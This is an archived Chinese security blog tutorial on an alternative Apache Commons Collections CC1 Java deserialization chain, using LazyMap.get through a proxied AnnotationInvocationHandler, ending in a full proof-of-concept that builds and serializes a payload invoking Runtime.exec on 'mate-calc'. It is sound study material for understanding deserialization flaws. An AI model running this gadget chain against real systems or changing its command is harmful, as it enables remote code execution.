---
title: JAVA反序列化——另一条CC1链
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/04/17/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-%E5%8F%A6%E4%B8%80%E6%9D%A1CC1%E9%93%BE
published_at: '2024-04-17'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: 之前的CC1链是利用TransformedMap的checkSetValue方法来调用ChainedTransformer.transform 而另一种写法是利用LazyMap.get方法走动态代理来调用ChainedTransformer.transform
  寻找我们看一下LazyMap类里的get方法 123456...
license: 版权归原作者所有
content_hash: sha256:c20cf7ed8e88db8c0e65678801776ba4eedf8eb901c5986dd76ae052219cfd83
---

> **原文标题**：JAVA反序列化——另一条CC1链
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/04/17/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-%E5%8F%A6%E4%B8%80%E6%9D%A1CC1%E9%93%BE>
> **发布日期**：2024-04-17 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

之前的CC1链是利用TransformedMap的checkSetValue方法来调用ChainedTransformer.transform

而另一种写法是利用LazyMap.get方法走动态代理来调用ChainedTransformer.transform

# 寻找

我们看一下LazyMap类里的get方法

```java
public Object get(Object key) {
    if (map.containsKey(key) == false) {
        Object value = factory.transform(key);      //这里调了factory的transform
        map.put(key, value);
        return value;
    }
    return map.get(key);
}
```

而这里的factory

```java
protected final Transformer factory;
```

是可以传的，也就是说到时候我们把factory的值传成ChainedTransformer，然后走进那个if里面就可以。

还是在AnnotationInvocationHandler类里的invoke方法：

```java
public Object invoke(Object var1, Method var2, Object[] var3) {
…………
     Object var6 = this.memberValues.get(var4);
…………
}
```

而这里的memberValues我们可以控制，所以我们只需要动态代理这个类，然后随便调用其中一个方法，就会触发invoke。然后因为AnnotationInvocationHandler的readObject可以接受一个map，就让它代理一个map

这就是整条链的思路：

![image-20240417210451418](./images/01.webp)

# 构造

我们详细来看看invoke方法：

```java
public Object invoke(Object var1, Method var2, Object[] var3) {
        String var4 = var2.getName();
        Class[] var5 = var2.getParameterTypes();
        if (var4.equals("equals") && var5.length == 1 && var5[0] == Object.class) {
            return this.equalsImpl(var3[0]);          //不要调用equals，不然直接return
        } else if (var5.length != 0) {     //判断参数是否为空，如果不为空，则抛出异常
            throw new AssertionError("Too many parameters for an annotation method");
        } else {
            switch (var4) {
                case "toString":
                    return this.toStringImpl();
                case "hashCode":
                    return this.hashCodeImpl();
                case "annotationType":
                    return this.type;
                default:
                    Object var6 = this.memberValues.get(var4);
                    if (var6 == null) {
                        throw new IncompleteAnnotationException(this.type, var4);
                    } else if (var6 instanceof ExceptionProxy) {
                        throw ((ExceptionProxy)var6).generateException();
                    } else {
                        if (var6.getClass().isArray() && Array.getLength(var6) != 0) {
                            var6 = this.cloneArray(var6);
                        }

                        return var6;
                    }
            }
        }
    }
```

也就是说，我们需要调用memberValues无参构造。

巧合的是，AnnotationInvocationHandler的readObject方法里的memberValues就是无参方法。

![image-20240417213150927](./images/02.webp)

---

看一下lazymap的decorate方法：

```java
public static Map decorate(Map map, Transformer factory) {
    return new LazyMap(map, factory);
}
```

那map还是放之前的hashmap，Transformer就放chainedTransformer：

```java
HashMap<Object,Object> map = new HashMap<>();
Map<Object,Object> lazyMap = LazyMap.decorate(map,chainedTransformer);
```

---

动态代理一个map：

```java
Class handler = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
Constructor constructorhandler = handler.getDeclaredConstructor(Class.class, Map.class);
constructorhandler.setAccessible(true);
InvocationHandler invocationHandler = (InvocationHandler) constructorhandler.newInstance(Override.class,lazyMap);

Map proxyedMap = (Map) Proxy.newProxyInstance(LazyMap.class.getClassLoader(), new Class[]{Map.class}, invocationHandler);
```

---

最后把这个代理给AnnotationInvocationHandler的readObject

```java
Object obj = constructorhandler.newInstance(Override.class,proxyedMap);
```

# 最终poc：

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.Map;

public class CC1_other {
    public static void main(String[] args) throws Exception {

        //序列化InvokerTransformer，反射调用exec函数执行命令。
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"mate-calc"})
        };
        ChainedTransformer chainedTransformer =  new ChainedTransformer(transformers);

        HashMap<Object,Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map,chainedTransformer);

        //动态代理
        Class handler = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructorhandler = handler.getDeclaredConstructor(Class.class, Map.class);
        constructorhandler.setAccessible(true);
        InvocationHandler invocationHandler = (InvocationHandler) constructorhandler.newInstance(Override.class,lazyMap);

        Map proxyedMap = (Map) Proxy.newProxyInstance(LazyMap.class.getClassLoader(), new Class[]{Map.class}, invocationHandler);

        Object obj = constructorhandler.newInstance(Override.class,proxyedMap);

        serialize(obj);
    }

    public static void serialize(Object obj) throws IOException{
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("serialize"));
        oos.writeObject(obj);
    }
}
```
